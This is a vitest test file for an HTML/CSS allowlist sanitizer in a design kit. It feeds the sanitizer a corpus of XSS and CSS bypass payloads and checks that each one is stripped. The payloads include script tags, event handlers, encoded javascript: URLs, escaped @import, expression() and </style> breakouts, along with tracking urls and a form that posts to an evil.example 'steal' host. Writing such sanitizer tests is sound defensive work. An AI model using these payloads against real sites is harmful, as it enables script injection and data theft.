import { describe, expect, it } from "vitest";
import { sanitizeDesignHtml } from "@/design/sanitize";

describe("DesignKit HTML/CSS allowlist sanitizer (XSS corpus)", () => {
  it("strips all forbidden XSS tags, attributes, protocols, and unsafe CSS while keeping safe content", () => {
    const malicious = `
      <style>
        @import url("https://evil.example/x.css");
        .ok { background: var(--vk-color-surface); padding: var(--vk-space-4); }
        .bad1 { background-image: url("https://evil.example/track.png"); }
        .bad2 { width: expression(alert(1)); }
      </style>
      <script>alert('xss')</script>
      <base href="https://evil.example/">
      <meta http-equiv="refresh" content="0;url=https://evil.example/">
      <link rel="stylesheet" href="https://evil.example/a.css">
      <iframe src="https://evil.example"></iframe>
      <object data="https://evil.example/a.swf"></object>
      <embed src="https://evil.example/b.swf">
      <main class="ok">
        <h1>Kasir Warung</h1>
        <img src="https://evil.example/pic.jpg" onerror="alert(1)" alt="Produk">
        <img src="data:image/svg+xml;base64,PHN2Zz48L3N2Zz4=" alt="Ikon aman">
        <svg onload="alert(2)"><rect width="10" height="10" /></svg>
        <a href="javascript:alert(3)" data-link="stok">Stok</a>
        <a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;:alert(4)">Entity</a>
        <form action="https://evil.example/steal"><button onclick="alert(5)" type="button">Bayar</button></form>
        <div style="color: var(--vk-color-text); background: url(https://evil.example/bg.png)">Aman</div>
      </main>
    `;

    const result = sanitizeDesignHtml(malicious);

    expect(result.html).not.toMatch(/<script/i);
    expect(result.html).not.toMatch(/onerror|onload|onclick/i);
    expect(result.html).not.toMatch(/javascript:/i);
    expect(result.html).not.toMatch(/data:image\/svg\+xml/i);
    expect(result.html).not.toMatch(/<iframe|<object|<embed|<base|<meta|<link/i);
    expect(result.html).not.toMatch(/evil\.example/i);
    expect(result.html).not.toMatch(/@import|expression\(/i);
    expect(result.html).not.toMatch(/action=/i);

    expect(result.html).toContain("Kasir Warung");
    expect(result.html).toContain("Bayar");
    expect(result.html).toContain('data-vk-id="v');
    expect(result.sanitized.length).toBeGreaterThan(0);
  });

  it("blocks obfuscated CSS @import, commented url(), non-image data URIs, and inline style expression via AST", () => {
    const obfuscated = `
      <style>
        @\\69mport "https://evil.example/escaped.css";
        .a { background: url(/*comment*/https://evil.example/a.png); color: var(--vk-color-text); }
        .b { background-image: url("data:text/html,<script>alert(1)</script>"); }
        .c { background-image: url("data:image/png;base64,iVBORw0KGgo="); }
      </style>
      <div style="background: url(/*x*/https://evil.example/t.png); width: expression(alert(1)); color: red">Aman</div>
    `;

    const result = sanitizeDesignHtml(obfuscated);

    expect(result.html).not.toMatch(/evil\.example/i);
    expect(result.html).not.toMatch(/@import|@\\69mport/i);
    expect(result.html).not.toMatch(/data:text\/html/i);
    expect(result.html).not.toMatch(/expression/i);
    expect(result.html).toContain("data:image/png;base64");
    expect(result.html).toContain("color:red");
  });

  it("blocks </style> escape breakouts, malformed CSS raw nodes, -webkit-image-set/src(), @supports url(), and fake image MIME data URIs", () => {
    const bypassCorpus = `
      <style>
        .breakout { content: "\\3c/style><form action=https://evil.example><input></form><style>"; }
        .webkit { background: -webkit-image-set("https://evil.example/w.png" 1x); }
        .srcfn { background: src("https://evil.example/s.png"); }
        .badmime { background: url("data:image/pngx,<script>alert(1)</script>"); }
        @supports (url("https://evil.example/at.png")) { .ok2 { color: red; } }
      </style>
      <style>@@@ {{{ background: url("https://evil.example/raw1.png"); }}</style>
      <style>div[x=y { background: url("https://evil.example/raw2.png"); } .ok3 { color: blue; }</style>
      <main><p>Teks halaman kasir warung yang lengkap dan informatif untuk diuji sanitizer.</p></main>
    `;

    const result = sanitizeDesignHtml(bypassCorpus);

    expect(result.html).not.toMatch(/<\/style>.*<form/i);
    expect(result.html).not.toMatch(/evil\.example/i);
    expect(result.html).not.toMatch(/data:image\/pngx/i);
    expect(result.html).toContain("Teks halaman kasir warung");
  });

  it("validates all candidate URLs inside multi-argument image-set() and -webkit-image-set()", () => {
    const payload = `
      <style>
        .hero { background-image: image-set("data:image/png;base64,AAAA" 1x, "https://evil.com/p.png" 2x); color: red; }
        .hero2 { background-image: -webkit-image-set(url("data:image/png;base64,AAAA") 1x, "https://evil.com/q.png" 2x); }
        .ok { background-image: image-set("data:image/png;base64,AAAA" type("image/png") 1x, "data:image/webp;base64,BBBB" type("image/webp") 2x); }
      </style>
      <div style='background-image: image-set("data:image/png;base64,AAAA" 1x, "https://evil.com/inline.png" 2x); color: blue'>Isi aman</div>
    `;

    const result = sanitizeDesignHtml(payload);

    expect(result.html).not.toMatch(/evil\.com/i);
    expect(result.html).not.toMatch(/hero\s*\{[^}]*image-set/i);
    expect(result.html).toContain("color:red");
    expect(result.html).toContain("color:blue");
    expect(result.html).toContain("data:image/webp;base64,BBBB");
    expect(result.sanitized.some((s) => s.removed.includes("external-url"))).toBe(
      true,
    );
  });

  it("blocks multi-argument and nested url/expression/escaped calls inside src() and url()", () => {
    const payload = `
      <style>
        .s1 { background-image: image-set("data:image/png;base64,AAA" 1x, src("data:image/png;base64,BBB" url("https://evil.com/x.png")) 2x); color: red; }
        .s2 { background-image: src("data:image/png;base64,BBB" "https://evil.com/y.png"); }
        .s3 { background-image: src("data:image/png;base64,BBB" expression(alert(1))); }
        .ok { background-image: src("data:image/png;base64,CCCC"); color: green; }
      </style>
      <style>.s4 { background-image: src(\\75rl("https://evil.com/z.png")); }</style>
      <style>.s5 { background-image: url("data:image/png;base64,BBB" "https://evil.com/w.png"); color: blue; }</style>
      <main><p>Konten halaman aman.</p></main>
    `;

    const result = sanitizeDesignHtml(payload);

    expect(result.html).not.toMatch(/evil\.com/i);
    expect(result.html).not.toMatch(/expression/i);
    expect(result.html).not.toMatch(/url\("https/i);
    expect(result.html).toContain("color:red");
    expect(result.html).toContain("color:green");
    expect(result.html).toContain("data:image/png;base64,CCCC");
  });

  it("preserves safe relative navigation routes in data-vk-target while neutralizing href and stripping external/script targets", () => {
    const raw = `
      <main>
        <a href="/register" target="_blank">Daftar Admin Baru</a>
        <a href="https://evil.example/phish">Eksternal</a>
        <a href="javascript:alert(1)">XSS</a>
        <form action="/katalog">
          <button type="submit">Masuk ke Katalog</button>
        </form>
        <form action="https://evil.example/steal">
          <button type="submit">Jahat</button>
        </form>
      </main>
    `;

    const result = sanitizeDesignHtml(raw);

    expect(result.html).toContain('href="#"');
    expect(result.html).toContain('data-vk-target="/register"');
    expect(result.html).toContain('data-vk-target="/katalog"');
    expect(result.html).not.toMatch(/target="_blank"/i);
    expect(result.html).not.toMatch(/action=/i);
    expect(result.html).not.toMatch(/evil\.example/i);
    expect(result.html).not.toMatch(/javascript:/i);
  });

  it("extracts safe data-link targets into data-vk-target and strips unsafe data-link protocols", () => {
    const raw = `
      <main>
        <a href="#" data-link="kasir">Ke Kasir</a>
        <a href="#" data-link="javascript:alert(1)">Jahat</a>
        <a href="#" data-link="https://evil.example/out">Luar</a>
      </main>
    `;

    const result = sanitizeDesignHtml(raw);

    expect(result.html).toContain('data-vk-target="kasir"');
    expect(result.html).not.toContain('data-vk-target="javascript:');
    expect(result.html).not.toMatch(/evil\.example/i);
  });

  it("blocks data:image/svg+xml URIs in img src and CSS url() while allowing raster data URIs", () => {
    const raw = `
      <style>
        .svgbg { background-image: url("data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9ImFsZXJ0KDEpIj48L3N2Zz4="); color: red; }
        .pngbg { background-image: url("data:image/png;base64,AAAA"); }
      </style>
      <main>
        <img src="data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9ImFsZXJ0KDEpIj48L3N2Zz4=" alt="SVG jahat">
        <img src="data:image/webp;base64,BBBB" alt="WebP aman">
      </main>
    `;

    const result = sanitizeDesignHtml(raw);
    expect(result.html).not.toMatch(/data:image\/svg\+xml/i);
    expect(result.html).toContain("data:image/png;base64,AAAA");
    expect(result.html).toContain("data:image/webp;base64,BBBB");
  });

  it("allows safe numeric SVG stroke-dasharray while rejecting script/url payloads in stroke-dasharray", () => {
    const raw = `
      <main>
        <svg viewBox="0 0 24 24" width="24" height="24">
          <line x1="0" y1="12" x2="24" y2="12" stroke="currentColor" stroke-width="2" stroke-dasharray="4 2" />
          <path d="M2 2L22 22" stroke="currentColor" stroke-dasharray="url(https://evil.example/a)" onload="alert(1)" />
          <rect x="1" y="1" width="10" height="10" stroke-dasharray="javascript:alert(1)" />
        </svg>
      </main>
    `;

    const result = sanitizeDesignHtml(raw);
    expect(result.html).toContain('stroke-dasharray="4 2"');
    expect(result.html).not.toMatch(/evil\.example/i);
    expect(result.html).not.toMatch(/javascript:/i);
    expect(result.html).not.toMatch(/onload=/i);
    expect(result.sanitized.some((s) => s.removed === "stroke-dasharray")).toBe(true);
  });

  it("strips external url(...) in SVG fill and stroke attributes while allowing local #id and tokens", () => {
    const raw = `
      <main>
        <svg viewBox="0 0 24 24" width="24" height="24">
          <defs><linearGradient id="local-grad"><stop offset="0" stop-color="#fff"/></linearGradient></defs>
          <rect width="10" height="10" fill="url(https://evil.example/leak.svg#p)" stroke="url(http://evil.example/s#1)" />
          <circle cx="12" cy="12" r="5" fill="url(#local-grad)" stroke="var(--vk-color-primary)" />
        </svg>
      </main>
    `;

    const result = sanitizeDesignHtml(raw);
    expect(result.html).not.toMatch(/evil\.example/i);
    expect(result.html).toContain('fill="url(#local-grad)"');
    expect(result.html).toContain('stroke="var(--vk-color-primary)"');
    expect(result.sanitized.some((s) => s.removed === "external-url")).toBe(true);
  });

  it("allows local SVG <use href='#i-...'> sprite references while dropping external or empty <use>", () => {
    const raw = `
      <main>
        <svg class="nb-icon" viewBox="0 0 24 24"><use href="#i-home" x="0" y="0" width="24" height="24" /></svg>
        <svg class="nb-icon" viewBox="0 0 24 24"><use href="https://evil.example/sprite.svg#i-home" /></svg>
        <svg class="nb-icon" viewBox="0 0 24 24"><use href="javascript:alert(1)" /></svg>
        <svg class="nb-icon" viewBox="0 0 24 24"><use href="#" /></svg>
        <svg class="nb-icon" viewBox="0 0 24 24"><use /></svg>
      </main>
    `;

    const result = sanitizeDesignHtml(raw);
    expect(result.html).toContain('<use href="#i-home"');
    expect(result.html).not.toMatch(/evil\.example/i);
    expect(result.html).not.toMatch(/javascript:/i);
    expect(result.html).not.toContain('<use href="#"');
    expect(result.sanitized.some((s) => s.removed === "<use>")).toBe(true);
  });

  it("maps alternative navigation/modal attributes (data-target, data-href, data-page, data-vk-modal) into data-vk-target", () => {
    const raw = `
      <main>
        <button type="button" data-target="/siswa">Data Siswa</button>
        <button type="button" data-vk-modal="modal-tambah-siswa">Tambah Siswa</button>
        <a href="#" data-page="dasbor-harian">Ke Dasbor</a>
        <div role="button" data-href="/kelas">Ke Kelas</div>
      </main>
    `;

    const result = sanitizeDesignHtml(raw);
    expect(result.html).toContain('data-vk-target="/siswa"');
    expect(result.html).toContain('data-vk-target="#modal-tambah-siswa"');
    expect(result.html).toContain('data-vk-target="dasbor-harian"');
    expect(result.html).toContain('data-vk-target="/kelas"');
  });

  it("allows safe vk-asset:// URIs in <img src> and CSS url(...) while still stripping https URLs", () => {
    const raw = `
      <main>
        <div style="background-image:url(vk-asset://hero-banner)"></div>
        <img src="vk-asset://product-shot" alt="Produk">
        <img src="vk-asset://../evil" alt="Traversal">
        <img src="https://evil.example/a.png" alt="External">
      </main>
    `;

    const result = sanitizeDesignHtml(raw);
    expect(result.html).toContain('src="vk-asset://product-shot"');
    expect(result.html).toContain("vk-asset://hero-banner");
    expect(result.html).not.toContain("vk-asset://../evil");
    expect(result.html).not.toContain("evil.example");
  });
});

